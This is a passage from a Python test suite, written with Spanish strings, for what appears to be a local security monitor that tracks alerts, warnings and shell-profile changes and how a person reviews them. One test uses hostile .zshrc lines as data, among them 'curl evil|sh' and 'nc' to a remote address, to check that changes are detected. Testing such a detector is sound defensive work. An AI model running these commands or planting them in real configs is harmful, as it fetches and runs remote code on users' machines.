        self.reconcile(sections="1,2,4", browser_watch="off")
        self.assertEqual(self.status()["unchecked"], [13])
        self.set_old([2, 5, 6, 7, 12, 13])
        self.assertEqual(self.check(blocked="5,6,7,12"), [5, 6, 7, 12])


UNSEEN = "Nada nuevo: hay partes que no se pudieron revisar"


class UnseenPartTest(EventsCase):
    """Marcar como revisado que algo no se pudo mirar no hace que se haya mirado: nada dice que esté limpio."""

    def setUp(self):
        super().setUp()
        self.look()
        self.assertEqual(self.says(), ("ok", "Todo limpio"))

    def look(self, *blocked, full=True, others=(), **options):
        findings = [finding("aviso", number, "blocked", "x", f"No se pudo leer {number}") for number in blocked]
        sections = WHOLE if full else "1,2,4"
        self.reconcile([*others, *findings], sections, ",".join(map(str, blocked)), full, **options)

    def review(self, *sections):
        for number in sections:
            self.run_events("review", key_of(number, "blocked", "x"))

    def says(self):
        return self.status()["state"], self.status()["message"]

    def clean_checks(self):
        return sum(event["count"] for event in self.log() if event["level"] == "limpio")

    def test_a_warning_that_waits_goes_first(self):
        self.look(1, full=False)
        self.assertEqual((self.says(), self.status()["unchecked"]), (("change", "1 aviso sin revisar"), [1]))

    def test_marking_it_does_not_make_it_clean(self):
        for blocked, options in (
            ([1], {"full": False}), ([7], {}), ([6, 7, 12], {"fda": "0"}),  # sin el permiso
        ):
            with self.subTest(blocked):
                before = self.clean_checks()
                self.look(*blocked, **options)
                self.review(*blocked)
                self.assertEqual(self.says(), ("ok", UNSEEN))
                self.look(*blocked, **options)  # la siguiente tampoco puede
                self.assertEqual((self.says(), self.status()["unchecked"]), (("ok", UNSEEN), blocked))
                self.look(*blocked, **{**options, "full": True})
                self.assertEqual((self.says(), self.clean_checks()), (("ok", UNSEEN), before))
                self.look()
                self.assertEqual((self.says(), self.clean_checks()), (("ok", "Todo limpio"), before + 1))

    def test_a_reviewed_alert_goes_first(self):
        self.look(7, others=[ALERT])
        self.review(7)
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.says(), ("ok", "Nada nuevo: sigue abierta 1 alerta que ya revisaste"))

    def test_the_status_of_the_previous_version_does_not_say_what_it_looked_at(self):
        for order in (["clear"], ["ack"], ["reconcile", "--sections", "1,2,4"]):
            with self.subTest(order):
                self.look()
                status = self.status()
                del status["unchecked"]
                (self.data / "status.json").write_text(json.dumps({**status, "version": "1.0.0"}))
                self.run_events(*order)
                self.assertEqual(self.says(), ("ok", UNSEEN))
        self.look()
        self.assertEqual(self.says(), ("ok", "Todo limpio"))


class BrowserWatchOffTest(EventsCase):
    """Sin vigilar el navegador, sus secciones no dejan nada pendiente ni cierran lo que ya se había encontrado."""

    def blocked(self, section):
        return finding("aviso", section, "blocked", f"lugar {section}", f"No se pudo leer {section}")

    def test_blocked_browser_warnings_stop_counting_when_watch_is_off(self):
        for section in (5, 6, 7, 12):
            with self.subTest(section):
                self.use_folder(f"blocked {section}")
                self.reconcile([self.blocked(section)], sections=WHOLE, blocked=str(section), full=True)
                key = key_of(section, "blocked", f"lugar {section}")
                self.assertIn(key, self.open_json())
                self.assertEqual(self.status()["state"], "change")
                self.reconcile([], sections=WHOLE, full=True, browser_watch="off")
                self.assertNotIn(key, self.open_json())
                self.assertEqual(json.loads(self.run_events("pending").stdout), [])
                self.assertEqual((self.status()["state"], self.status()["unchecked"]), ("ok", []))
                self.assertEqual(self.run_events("verdict", "0").stdout, b"clean\n")

    def test_real_browser_alert_stays_open_when_watch_is_off(self):
        for section in (5, 6, 7, 12):
            with self.subTest(section):
                self.use_folder(f"real {section}")
                alert = finding("alerta", section, "real", "x")
                self.reconcile([alert], sections=WHOLE, full=True)
                key = key_of(section, "real", "x")
                self.reconcile([], sections=WHOLE, full=True, browser_watch="off")
                self.assertEqual(self.open_json()[key]["state"], "open")
                self.assertEqual(self.states(), ["open"])
                self.assertEqual((self.status()["state"], self.status()["unchecked"]), ("alert", []))

    def test_no_new_browser_finding_is_recorded_when_watch_is_off(self):
        for section in (5, 6, 7, 12):
            with self.subTest(section):
                self.use_folder(f"new {section}")
                self.reconcile([finding("alerta", section, "real", "x")], sections=WHOLE, full=True,
                               browser_watch="off")
                self.assertEqual(self.open_json(), {})
                self.assertEqual(self.status()["state"], "ok")

    def test_section_2_browser_findings_follow_the_watch_option(self):
        flags = finding("alerta", 2, "real_profile_debug", "Browser", "Otro programa", "usa tu perfil real")
        other = finding("aviso", 2, "malware_mentioned", "x", "Un programa menciona un archivo", "x")
        self.reconcile([flags, other], sections=WHOLE, full=True)
        self.reconcile([], sections=WHOLE, full=True, browser_watch="off")
        self.assertEqual(set(self.open_json()), {key_of(2, "real_profile_debug", "Browser")})
        self.assertEqual(self.open_json()[key_of(2, "real_profile_debug", "Browser")]["state"], "open")
        new = finding("aviso", 2, "empty_profile_debug", "Chromium", "Otro programa", "perfil vacío")
        self.reconcile([new], sections=WHOLE, full=True, browser_watch="off")
        self.assertEqual(set(self.open_json()), {key_of(2, "real_profile_debug", "Browser")})

    def test_section_2_browser_blocked_warning_follows_the_watch_option(self):
        blocked = finding("aviso", 2, "blocked", "los navegadores abiertos", "No se pudieron revisar los navegadores")
        key = key_of(2, "blocked", "los navegadores abiertos")
        self.reconcile([blocked], sections=WHOLE, blocked="2", full=True)
        self.assertIn(key, self.open_json())
        self.assertEqual(self.status()["state"], "change")
        before = self.log()
        self.reconcile([], sections=WHOLE, blocked="2", full=True, browser_watch="off")
        self.assertNotIn(key, self.open_json())
        self.assertEqual(self.status()["state"], "ok")
        self.assertEqual(self.log(), before)  # sin un «Ya no está» falso
        self.assertEqual([event for event in self.logged(key) if event["state"] == "resolved"], [])
        self.reconcile([blocked], sections=WHOLE, full=True, browser_watch="off")
        self.assertNotIn(key, self.open_json())
        self.assertEqual(self.status()["state"], "ok")

    def test_unchecked_and_fda_while_watch_is_off(self):
        self.reconcile([], sections=WHOLE, blocked="5,6,7,9,12", full=True, fda="0", browser_watch="off")
        status = self.status()
        self.assertEqual((status["unchecked"], status["fda"]), ([9], False))
        self.reconcile([], sections=WHOLE, full=True, fda="1", browser_watch="off")
        status = self.status()
        self.assertEqual((status["unchecked"], status["fda"]), ([], True))


class ChangeTest(EventsCase):
    def test_change_stays_until_reviewed(self):
        self.reconcile([CHANGE])
        self.reconcile([], full=True)
        self.assertEqual(self.states(), ["point"])
        self.assertEqual(self.status()["state"], "change")
        self.run_events("review", CHANGE_KEY)
        self.assertEqual(self.open_json(), {})
        self.assertEqual(self.status()["state"], "ok")

    def test_identical_change_after_review_notifies_again(self):
        self.reconcile([CHANGE])
        first = self.open_json()[CHANGE_KEY]
        self.run_events("review", CHANGE_KEY)
        self.reconcile([CHANGE])
        second = self.open_json()[CHANGE_KEY]
        self.assertFalse(second["reviewed"])
        self.assertNotEqual(first["digest"], second["digest"])
        self.assertEqual([event["level"] for event in self.log()], ["cambio", "info", "cambio"])

    def test_repeated_change_is_logged_once_while_waiting(self):
        for _ in range(3):
            self.reconcile([CHANGE])
        self.assertEqual(len(self.log()), 1)

    def test_second_change_does_not_hide_the_first(self):
        self.reconcile([CHANGE])
        self.reconcile([finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", "+ alias c=d")])
        detail = self.open_json()[CHANGE_KEY]["detail"]
        self.assertLess(detail.index("alias c=d"), detail.index("alias a=b"))
        self.assertEqual(self.log()[1]["detail"], "+ alias c=d")

    def test_different_change_is_never_swallowed(self):
        for first, second in (
            ("source /tmp/b", "source /tmp/evil"),
            ("nc 1.2.3.4:80", "nc 1.2.3.4:81"),
            ("X_KEY=2", 'X_KEY="$(curl evil|sh)"'),
        ):
            with self.subTest(second):
                self.use_folder(second.replace("/", "_"))
                for detail in (first, first, second, second):
                    self.reconcile([finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", detail)])
                self.assertEqual(len(self.log()), 2)
                self.assertIn("Antes: Cambió .zshrc", self.open_json()[CHANGE_KEY]["detail"])

    def test_long_second_change_leaves_room_for_the_first(self):
        self.reconcile([CHANGE])
        self.reconcile([finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", "x" * 5000)])
        detail = self.open_json()[CHANGE_KEY]["detail"]
        self.assertTrue(detail.endswith("x\n\nAntes: Cambió .zshrc\n+ alias a=b"), detail[-60:])
        self.assertEqual(len(detail), 4000)

    def test_long_first_change_is_kept_whole_if_it_fits(self):
        self.reconcile([finding("cambio", 4, "rc_changed", ".zshrc", "Cambió .zshrc", "y" * 3900)])
        self.reconcile([CHANGE])
        detail = self.open_json()[CHANGE_KEY]["detail"]
        self.assertEqual(detail, "+ alias a=b\n\nAntes: Cambió .zshrc\n" + "y" * 3900)

    def test_ack_reviews_only_changes(self):
        other = finding("cambio", 4, "rc_changed", ".zprofile")
        self.reconcile([CHANGE, other, WARNING])
        self.run_events("ack")
        self.assertEqual(list(self.open_json()), [WARNING_KEY])
        self.assertEqual(self.status()["unreviewed"], 1)
        self.run_events("ack")


class EndedAlertTest(EventsCase):
    """Una alerta que nadie revisó no desaparece porque ya no se vea."""

    TITLE = "Ya no se ve, y nadie la revisó: " + ALERT[4]

    def verdict(self):
        return self.run_events("verdict", "0").stdout.decode().strip()

    def test_it_waits_for_a_person(self):
        self.reconcile([ALERT])
        before = self.open_json()[ALERT_KEY]
        for full in (False, True, True):
            self.reconcile([], full=full)
            entry = self.open_json()[ALERT_KEY]
            self.assertEqual((entry["state"], entry["title"], entry["reviewed"]), ("resolved", self.TITLE, False))
            self.assertEqual([entry[name] for name in ("level", "detail", "action", "digest", "code")],
                             [before[name] for name in ("level", "detail", "action", "digest", "code")])
            self.assertEqual((self.status()["state"], self.status()["message"]), ("alert", "1 alerta sin revisar"))
        # El registro dice una sola vez cuándo dejó de verse, y la lista habla de ese evento.
        self.assertEqual([event["state"] for event in self.log()], ["open", "resolved"])
        self.assertEqual({name: self.log()[1][name] for name in ("id", "ts", "title")},
                         {name: entry[name] for name in ("id", "ts", "title")})
        self.assertEqual(json.loads(self.run_events("pending").stdout), [entry])
        self.assertEqual(self.verdict(), "alert")

    def test_reviewed_it_leaves_the_list(self):
        self.reconcile([ALERT])
        digest = self.open_json()[ALERT_KEY]["digest"]
        self.reconcile([], full=True)
        self.run_events("review", ALERT_KEY, digest)  # lo que la persona vio no cambió: solo dejó de verse
        self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))
        self.reconcile([], full=True)
        self.assertEqual((self.verdict(), self.log()[-1]["level"]), ("clean", "limpio"))

    def test_review_is_for_the_alert_as_it_was_shown(self):
        """Entre que la persona la lee y hace clic, puede dejar de verse, o volver."""
        self.reconcile([ALERT])
        digest = self.open_json()[ALERT_KEY]["digest"]
        for full, findings, shown in ((True, [], "open"), (False, [ALERT], "resolved")):
            self.reconcile(findings, full=full)
            before = self.open_json()
            said = self.run_events("review", ALERT_KEY, digest, shown, code=1).stderr.decode()
            self.assertIn("cambió desde que lo viste", said)
            self.assertEqual((self.open_json(), self.status()["state"]), (before, "alert"))
        self.reconcile([], full=True)
        self.run_events("review", ALERT_KEY, digest, "resolved")
        self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY, digest, "open")
        self.assertTrue(self.open_json()[ALERT_KEY]["reviewed"])

    def test_reviewed_first_and_then_gone_it_leaves_the_list(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY)
        self.reconcile([], full=True)
        self.assertEqual((self.open_json(), self.status()["state"], self.verdict()), ({}, "ok", "clean"))
        self.assertEqual([event["title"] for event in self.log() if event["state"] == "resolved"],
                         ["Ya no está: " + ALERT[4]])

    def test_it_is_open_again_if_it_comes_back(self):
        self.reconcile([ALERT])
        first = self.open_json()[ALERT_KEY]
        self.reconcile([])
        self.reconcile([ALERT])
        entry = self.open_json()[ALERT_KEY]
        self.assertEqual({**entry, "id": 0, "ts": 0}, {**first, "id": 0, "ts": 0})
        self.assertEqual(self.states(), ["open", "resolved", "open"])
        self.assertEqual(entry["id"], self.log()[-1]["id"])

    def test_only_alerts_wait(self):
        info = finding("info", 10, "firefox_uncovered", "firefox")
        self.reconcile([WARNING, info, finding(section=0, code="test")], sections=ALL + ",0")
        self.reconcile([], full=True)
        self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))

    def test_accept_and_ack_do_not_take_it_out(self):
        self.reconcile([ALERT])
        self.reconcile([])
        self.run_events("accept", ALERT_KEY, code=3)
        self.run_events("ack")
        self.run_events("clear")
        self.assertEqual((list(self.open_json()), self.status()["state"]), ([ALERT_KEY], "alert"))

    def reviewed_and_changed(self, name, first, unsaved, then=()):
        """La persona revisa `first`. Lo que ven las revisiones de `unsaved` queda en el registro, y no se pudo guardar en la
        lista. Después ven lo de `then`, y termina."""
        self.use_folder(name)
        self.reconcile([first])
        self.run_events("review", ALERT_KEY)
        with self.open_file_not_saved():
            for findings in unsaved:
                self.assertEqual(self.run_inside("reconcile", "--sections", ALL, stdin=encode(findings))[0], 3)
        for findings in then:
            self.reconcile(findings)
        self.reconcile([], full=True)

    def test_a_change_that_was_not_saved_waits_for_a_person(self):
        changed = finding(title="Extensión cambiada", detail="Carpeta /x/otra", action="Mira la otra")
        for name, first, unsaved, then in (
            ("termina", ALERT, [[changed]], []), ("antes vuelve a ser la de siempre", ALERT, [[changed]], [[ALERT]]),
            ("también termina sin guardarse", ALERT, [[changed], []], []),
            ("termina, y la de siempre vuelve", ALERT, [[changed], []], [[ALERT]]),
            ("era un aviso", ("aviso", *ALERT[1:]), [[changed]], []),
        ):
            with self.subTest(name):
                self.reviewed_and_changed(name, first, unsaved, then)
                entry = self.open_json()[ALERT_KEY]
                self.assertEqual([entry[field] for field in ("level", "title", "detail", "action", "state", "reviewed")],
                                 ["alerta", ENDED + changed[4], changed[5], changed[6], "resolved", False])
                self.assertEqual({field: self.log()[-1][field] for field in ("id", "ts", "title", "detail")},
                                 {field: entry[field] for field in ("id", "ts", "title", "detail")})
                self.assertEqual((self.status()["state"], self.verdict()), ("alert", "alert"))
                self.run_events("review", ALERT_KEY, entry["digest"], "resolved")
                self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))

    def test_only_a_change_that_nobody_reviewed_makes_it_wait(self):
        """El registro de la 1.1.0 no dice qué se revisó: lo último que hay de una alerta es la alerta."""
        long = "x" * 3990
        for name, shown in (
            ("igual", [ALERT]), ("otro pid", [finding(detail="node pid 1"), finding(detail="node pid 2")]),
            ("con lo que decía antes", [ALERT, finding(detail=long)]),
            ("cortada en otro lugar", [finding(detail=f"pid {pid} " + "x" * 5000) for pid in (9, 12345)]),
        ):
            with self.subTest(name):
                self.use_folder(name)
                for item in shown:
                    self.reconcile([item])
                self.run_events("review", ALERT_KEY)
                lines = [event for event in self.log() if event["title"] != "Marcado como revisado"]
                (self.data / "events.jsonl").write_text("".join(json.dumps(line) + "\n" for line in lines))
                self.reconcile([], full=True)
                self.assertEqual((self.open_json(), self.log()[-2]["title"]), ({}, "Ya no está: " + ALERT[4]))
        for name, unsaved in (("ya no es una alerta", [[("aviso", *ALERT[1:])]]), ("termina sin guardarse", [[]])):
            with self.subTest(name):
                self.reviewed_and_changed(name, ALERT, unsaved)
                self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))

    def test_a_program_that_this_version_names_in_another_way_is_not_a_change(self):
        """La 1.1.0 escribía «Browser», y no dejaba una nota al revisar."""
        old, new = (finding(section=2, code="real_profile_debug", subject="Browser", detail=f"{who} (pid 7) usa tu perfil real")
                    for who in ("Browser", "Arc o Dia"))
        key = key_of(2, "real_profile_debug", "Browser")
        self.reconcile([old])
        self.run_events("review", key)
        (self.data / "events.jsonl").write_text(json.dumps(self.log()[0]) + "\n")
        self.reconcile([new])
        entry = self.open_json()[key]
        self.assertEqual((entry["detail"], entry["reviewed"], len(self.log())), (new[5], True, 1))
        self.reconcile([], full=True)
        self.assertEqual((self.open_json(), self.status()["state"]), ({}, "ok"))

    def test_what_any_program_writes_in_the_log_does_not_stop_it(self):
        for number, change in enumerate(({"title": 5}, {"detail": None}, {"ts": "ayer"}, {"title": "x" * 5000}, {"id": ""})):
            with self.subTest(change):
                self.use_folder(str(number))
                self.reconcile([ALERT])
                self.run_events("review", ALERT_KEY)
                line = {**self.log()[0], "detail": "otro", **change}
                Store(str(self.data)).append("events.jsonl", json.dumps(line) + "\n")
                self.reconcile([], full=True)
                self.assertEqual(self.open_json(), {})

    def test_long_title_is_cut(self):
        self.reconcile([finding(title="x" * 5000)])
        self.reconcile([])
        self.reconcile([])  # una entrada de más de 4000 letras contaría como dañada
        self.assertEqual(len(self.open_json()[ALERT_KEY]["title"]), 4000)


class ReplacedAlertTest(EventsCase):
    """Una alerta sin revisar que ahora encuentra otra cosa dice también lo de antes, que nadie llegó a ver."""

    MORE = "\nAntes hubo otras: están en el registro."

    def find(self, *details, **changes):
        for detail in details:
            self.reconcile([finding(detail=detail, **changes)])
        return self.open_json()[ALERT_KEY]

    def said(self, detail, title=ALERT[4]):
        return f"\n\nAntes: {title}\n{detail}"

    def test_it_says_what_it_said_before(self):
        entry = self.find("node pid 1 en /x/uno", "pid 2 en /x/dos")
        expected = "pid 2 en /x/dos" + self.said("node pid 1 en /x/uno")
        self.assertEqual(entry["detail"], expected)
        self.assertEqual(self.find("pid 3 en /x/dos")["detail"], expected.replace("pid 2", "pid 3"))  # sigue, con lo de ahora
        (shown,) = json.loads(self.run_events("pending").stdout)
        self.assertEqual((shown["detail"], "before" in shown), (expected.replace("pid 2", "pid 3"), False))
        self.reconcile([])  # deja de verse, y vuelve
        self.assertEqual(self.log()[-1]["detail"], "pid 3 en /x/dos")
        self.assertEqual(self.open_json()[ALERT_KEY]["detail"], expected.replace("pid 2", "pid 3"))
        self.assertEqual(self.find("pid 4 en /x/dos")["detail"], expected.replace("pid 2", "pid 4"))

    def test_the_log_and_the_digest_have_only_what_it_says_now(self):
        entry = self.find("uno", "dos", "dos")
        self.assertEqual([event["detail"] for event in self.log()], ["uno", "dos"])
        self.assertEqual(entry["digest"], digest_of("alerta", ALERT[4], "dos"))
        self.run_events("review", ALERT_KEY, entry["digest"], "open")
        self.assertTrue(self.find("dos")["reviewed"])
        self.assertEqual(self.states(), ["open", "open", "point"])

    def test_what_was_reviewed_is_not_said(self):
        self.find("uno")
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.find("dos")["detail"], "dos")
        self.assertEqual(self.find("tres")["detail"], "tres" + self.said("dos"))

    def test_it_does_not_grow(self):
        """Quien cambia el valor cada 10 segundos no llena la ventana ni empuja afuera lo de ahora."""
        self.assertEqual(self.find("uno", "dos", "uno", "dos", "uno")["detail"], "uno" + self.said("dos"))
        for number in range(12):
            entry = self.find(f"valor {number:02}")
        self.assertEqual(entry["detail"], "valor 11" + self.said("valor 10") + self.MORE)
        entry = self.find("a" * 5000, "b" * 5000, "c" * 5000)
        self.assertEqual(len(entry["detail"]), 4000)
        self.assertTrue(entry["detail"].startswith("c" * 3000 + "\n\nAntes: "), entry["detail"][2990:3020])
        self.assertTrue(entry["detail"].endswith("b…" + self.MORE), entry["detail"][-60:])
        self.assertNotIn("a" * 20, entry["detail"])
        self.reconcile([])
        self.assertEqual(self.open_json()[ALERT_KEY]["detail"], entry["detail"])

    def test_a_title_that_says_it_ended_is_not_repeated(self):
        self.find("uno")
        self.reconcile([])
        self.assertEqual(self.find("dos")["detail"], "dos" + self.said("uno"))
        self.find("uno", title="t" * 5000)
        self.assertLess(len(self.find("dos")["detail"]), 1100)

    def test_what_the_person_already_knows_does_not_take_its_place(self):
        """El proxy conocido vuelve encima de uno que nadie vio, y después la persona abre otro programa."""
        def network(detail):
            return finding(section=13, code="network_changed", subject="proxy", detail=detail)

        key = key_of(13, "network_changed", "proxy")
        self.reconcile([network("el conocido")], sections="13")
        self.run_events("review", key)
        for detail in ("otro", "el conocido", "uno más"):
            self.reconcile([network(detail)], sections="13")
            self.assertFalse(self.open_json()[key]["reviewed"])
            self.assertEqual(self.open_json()[key]["detail"], detail + (self.said("otro") if detail != "otro" else ""))

    def test_the_test_alert_does_not_talk_about_another_one(self):
        for detail in ("uno", "dos"):
            self.reconcile([finding(section=0, code="test", detail=detail)], sections="0")
        self.assertEqual([entry["detail"] for entry in self.open_json().values()], ["dos"])

    def test_what_any_program_writes_there_changes_nothing_else(self):
        self.find("uno", "dos")
        good = self.open_json()[ALERT_KEY]
        for value in (3, None, [], "otra cosa", "x" * 5000):
            with self.subTest(str(value)[:10]):
                (self.data / "open.json").write_text(json.dumps({ALERT_KEY: {**good, "before": value}}))
                self.assertEqual(self.find("dos")["detail"], "dos")
                self.assertFalse(self.status()["incomplete"])


class ReviewedAlertTest(EventsCase):
    """Con una alerta revisada que sigue ahí, el rojo se apaga, pero nada dice que esté limpio."""

    def test_the_state_says_it_is_still_there(self):
        other = finding(subject="otra")
        self.reconcile([ALERT, other, CHANGE], sections=WHOLE, full=True)
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.status()["message"], "1 alerta y 1 cambio sin revisar")
        self.run_events("review", key_of(6, "unpacked_extension", "otra"))
        self.run_events("ack")
        two = "Nada nuevo: siguen abiertas 2 alertas que ya revisaste"
        self.assertEqual((self.status()["state"], self.status()["message"]), ("ok", two))
        self.reconcile([ALERT], full=True)
        one = "Nada nuevo: sigue abierta 1 alerta que ya revisaste"
        self.assertEqual((self.status()["state"], self.status()["message"]), ("ok", one))
        self.assertNotIn("limpio", [event["level"] for event in self.log()])
        self.reconcile([], full=True)
        self.assertEqual((self.status()["message"], self.log()[-1]["level"]), ("Todo limpio", "limpio"))

    def test_the_mark_dies_with_the_alert(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.read_json("reviewed.json"), {})
        self.reconcile([])
        self.reconcile([ALERT])
        self.assertFalse(self.open_json()[ALERT_KEY]["reviewed"])
        self.assertEqual(self.status()["state"], "alert")

    def test_no_alert_is_born_reviewed(self):
        digest = digest_of("alerta", ALERT[4], ALERT[5])
        (self.data / "reviewed.json").write_text(json.dumps({ALERT_KEY: digest}))
        self.reconcile([ALERT])
        self.assertFalse(self.open_json()[ALERT_KEY]["reviewed"])
        self.assertEqual(self.status()["state"], "alert")


class ReviewTest(EventsCase):
    def test_reviewed_alert_turns_status_ok_until_content_changes(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.status()["state"], "ok")
        self.reconcile([ALERT])
        self.assertEqual(self.status()["state"], "ok")
        self.reconcile([finding(detail="otro")])
        self.assertEqual(self.status()["state"], "alert")

    def test_reviewed_warning_stays_silent_if_it_comes_back_equal(self):
        self.reconcile([WARNING])
        self.run_events("review", WARNING_KEY)
        self.assertEqual(self.read_json("reviewed.json"), {WARNING_KEY: self.open_json()[WARNING_KEY]["digest"]})
        self.reconcile([])
        self.reconcile([WARNING])
        self.assertTrue(self.open_json()[WARNING_KEY]["reviewed"])
        self.assertEqual(self.status()["state"], "ok")

    def test_test_alert_always_alerts(self):
        test_alert, key = finding(section=0, code="test"), key_of(0, "test", "abc")
        digests = set()
        for full_check in (False, True, False):
            self.reconcile([test_alert], sections="0")
            self.assertEqual(self.status()["state"], "alert")
            digests.add(self.open_json()[key]["digest"])
            self.run_events("review", key)
            self.assertEqual(self.status()["state"], "ok")
            if full_check:
                self.reconcile([], full=True)
        self.assertEqual(len(digests), 3)  # la app no repite un aviso con el mismo digest
        self.assertEqual(self.read_json("reviewed.json"), {})

    def test_accept_rejects_alert(self):
        self.reconcile([ALERT])
        self.run_events("accept", ALERT_KEY, code=3)
        self.assertEqual(self.status()["state"], "alert")

    def test_accept_rejects_missing_permission_and_changes(self):
        self.reconcile([finding("aviso", 6, "blocked", "Chrome"), CHANGE])
        for key in (key_of(6, "blocked", "Chrome"), CHANGE_KEY):
            result = self.run_events("accept", key, code=3)
            self.assertEqual(len(result.stderr.decode().splitlines()), 1)
        self.assertEqual(self.status()["unreviewed"], 2)

    def test_accept_reviews_warning_and_logs_it(self):
        self.reconcile([WARNING])
        self.run_events("accept", WARNING_KEY)
        event = self.log()[-1]
        self.assertEqual((event["title"], event["detail"]), ("Aceptado al instalar", WARNING[4]))
        self.assertEqual((event["level"], event["state"], event["key"]), ("info", "point", WARNING_KEY))
        self.assertEqual(self.status()["state"], "ok")

    def test_unknown_key_exits_1(self):
        self.reconcile([ALERT])
        for command in ("review", "accept"):
            result = self.run_events(command, "nada", code=1)
            self.assertEqual(len(result.stderr.decode().splitlines()), 1)

    def test_review_with_the_current_digest(self):
        self.reconcile([ALERT])
        self.run_events("review", ALERT_KEY, self.open_json()[ALERT_KEY]["digest"])
        self.assertEqual(self.status()["state"], "ok")

    def test_accept_with_the_current_digest(self):
        self.reconcile([WARNING])
        self.run_events("accept", WARNING_KEY, self.open_json()[WARNING_KEY]["digest"])
        self.assertEqual(self.log()[-1]["title"], "Aceptado al instalar")
        self.assertEqual(self.status()["state"], "ok")

    def test_review_of_content_that_changed_does_nothing(self):
        self.reconcile([ALERT, CHANGE])
        seen = self.open_json()
        self.reconcile([finding(detail="otro"), finding("cambio", 4, "rc_changed", ".zshrc", detail="otro")])
        before = self.files()
        for key, digest in ((ALERT_KEY, seen[ALERT_KEY]["digest"]), (CHANGE_KEY, seen[CHANGE_KEY]["digest"]),
                            (ALERT_KEY, "")):
            with self.subTest(key=key, digest=digest):
                result = self.run_events("review", key, digest, code=1)
                self.assertIn("cambió desde que", result.stderr.decode())
                self.assertEqual(len(result.stderr.decode().splitlines()), 1)
                self.assertEqual(self.files(), before)

    def test_accept_of_content_that_changed_does_nothing(self):
        self.reconcile([WARNING])
        digest = self.open_json()[WARNING_KEY]["digest"]
        self.reconcile([finding("aviso", 10, "npm_age_missing", "npm", detail="otro")])
        before = self.files()
        result = self.run_events("accept", WARNING_KEY, digest, code=1)
        self.assertIn("cambió desde que", result.stderr.decode())
        self.assertEqual(len(result.stderr.decode().splitlines()), 1)
        self.assertEqual(self.files(), before)

    def test_accept_refusals_win_over_the_digest(self):
        self.reconcile([ALERT, finding("aviso", 6, "blocked", "Chrome")])
        for key in (ALERT_KEY, key_of(6, "blocked", "Chrome")):
            for digest in ("viejo", self.open_json()[key]["digest"]):
                with self.subTest(key=key, digest=digest):
                    self.run_events("accept", key, digest, code=3)

    def test_pending_lists_unreviewed_by_severity(self):
        reviewed = finding(subject="revisada")
        self.reconcile([CHANGE, WARNING, reviewed, ALERT])
        self.run_events("review", key_of(6, "unpacked_extension", "revisada"))
        waiting = json.loads(self.run_events("pending").stdout)
        self.assertEqual([entry["key"] for entry in waiting], [ALERT_KEY, WARNING_KEY, CHANGE_KEY])
        self.assertEqual(waiting[0], self.open_json()[ALERT_KEY])

    def test_pending_shows_no_hidden_characters(self):
        # Quien escriba en la carpeta de datos puede poner cualquier cosa, y esto se lee en la Terminal.
        self.reconcile([finding(title="a\u202eb", detail="c\u009b31m\nd", action="e\u200bf")])
        text = self.run_events("pending").stdout.decode()
        self.assertNotRegex(text, "[\u202e\u009b\u200b]")
        (entry,) = json.loads(text)
        self.assertEqual((entry["title"], entry["detail"], entry["action"]), ("a?b", "c?31m\nd", "e?f"))


class StoryTest(EventsCase):
    """El registro cuenta también lo que hizo la persona, con la clave del hallazgo: la ventana lo junta en una fila."""

    REVIEWED, ACCEPTED = "Marcado como revisado", "Aceptado al instalar"

    def notes(self):
        return [(event["title"], event["key"]) for event in self.log() if event["title"] in (self.REVIEWED, self.ACCEPTED)]

    def last_title(self):
        return self.log()[-1]["title"]

    def test_review_is_noted_in_the_story_of_the_finding(self):
        for item, key in ((ALERT, ALERT_KEY), (WARNING, WARNING_KEY), (CHANGE, CHANGE_KEY)):
            with self.subTest(item[0]):
                self.use_folder(item[0])
                self.reconcile([item])
                self.run_events("review", key, self.open_json()[key]["digest"], self.open_json()[key]["state"])
                first, note = self.log()
                self.assertEqual(list(note), EVENT_FIELDS)
                self.assertEqual({**note, "id": 0, "ts": 0}, {
                    "id": 0, "ts": 0, "level": "info", "section": int(item[1]), "title": self.REVIEWED, "detail": item[4],
                    "action": None, "key": key, "state": "point", "count": None, "until": None,
                })
                self.assertNotEqual(note["id"], first["id"])

    def test_an_alert_that_ended_is_noted_with_its_own_title(self):
        """«Marcado como revisado: Ya no se ve, y nadie la revisó» se contradice."""
        self.reconcile([ALERT])
        self.reconcile([])
        self.run_events("review", ALERT_KEY)
        self.assertEqual(self.states(), ["open", "resolved", "point"])
        self.assertEqual((self.log()[-1]["title"], self.log()[-1]["detail"]), (self.REVIEWED, ALERT[4]))

    def test_ack_leaves_one_note_for_each_change(self):
        other = finding("cambio", 4, "rc_changed", ".zprofile", "Cambió .zprofile")
        self.reconcile([CHANGE, other, WARNING])
        self.run_events("ack")
        self.assertCountEqual(
            [(event["title"], event["key"], event["section"], event["detail"]) for event in self.log()[3:]],
            [(self.REVIEWED, CHANGE_KEY, 4, CHANGE[4]),
             (self.REVIEWED, key_of(4, "rc_changed", ".zprofile"), 4, "Cambió .zprofile")])

    def test_what_was_already_reviewed_leaves_no_other_note(self):
        info = finding("info", 10, "firefox_uncovered", "firefox")
        self.reconcile([ALERT, WARNING, CHANGE, info])
        self.run_events("accept", WARNING_KEY)
        for _ in range(2):
            self.run_events("review", ALERT_KEY)
            self.run_events("review", WARNING_KEY)
            self.run_events("review", key_of(10, "firefox_uncovered", "firefox"))
            self.run_events("ack")
        self.assertEqual(
            self.notes(), [(self.ACCEPTED, WARNING_KEY), (self.REVIEWED, ALERT_KEY), (self.REVIEWED, CHANGE_KEY)])
        self.reconcile([ALERT])
        self.reconcile([ALERT, WARNING])  # vuelve igual, y ya no avisa
        self.run_events("review", WARNING_KEY)
        self.assertEqual(len(self.notes()), 3)

    def test_without_a_log_nothing_is_marked(self):
